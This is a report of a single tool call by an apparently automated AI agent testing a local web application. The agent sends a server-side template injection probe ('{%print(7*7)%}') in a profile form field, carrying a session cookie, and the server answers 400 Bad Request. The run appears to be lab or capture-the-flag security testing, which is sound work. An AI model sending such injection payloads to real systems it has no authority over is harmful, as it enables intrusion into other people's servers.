# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: step1_post_profile_print_ssti
- **Call ID**: 3JDPWjXRy9qXimxHOstZYcktVFV

## Parameters

Parameter generation took **6.12s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "step1_post_profile_print_ssti",
  "params": {
    "url": "http://127.0.0.1:32848/profile",
    "method": "POST",
    "post-params": "name={%print(7*7)%}&lastname=Doe&email=test@test.com",
    "redirect-times": 0,
    "timeout": 10
  }
}

<|TOOL_PARAM_headers_RqpbE|>
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
<|TOOL_PARAM_headers_END_RqpbE|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: POST
post-params: name={%print(7*7)%}&lastname=Doe&email=test@test.com
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32848/profile)
[info] request packet (386 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI
Content-Type: application/x-www-form-urlencoded
Content-Length: 68

name=%7B%25print%287%2A7%29%25%7D&lastname=Doe&email=test%40test.com
[info] remote 127.0.0.1:32848 is open
[info] dns: 282ns, connect: 195.305µs, server: 9.029086ms, total: 9.609926ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] response packet [size:422] saved to /home/djx/yakit-projects/temp/http-response-109147331.txt
[info] response packet (422 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 05:58:30 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

``````````

## STDERR

(empty)
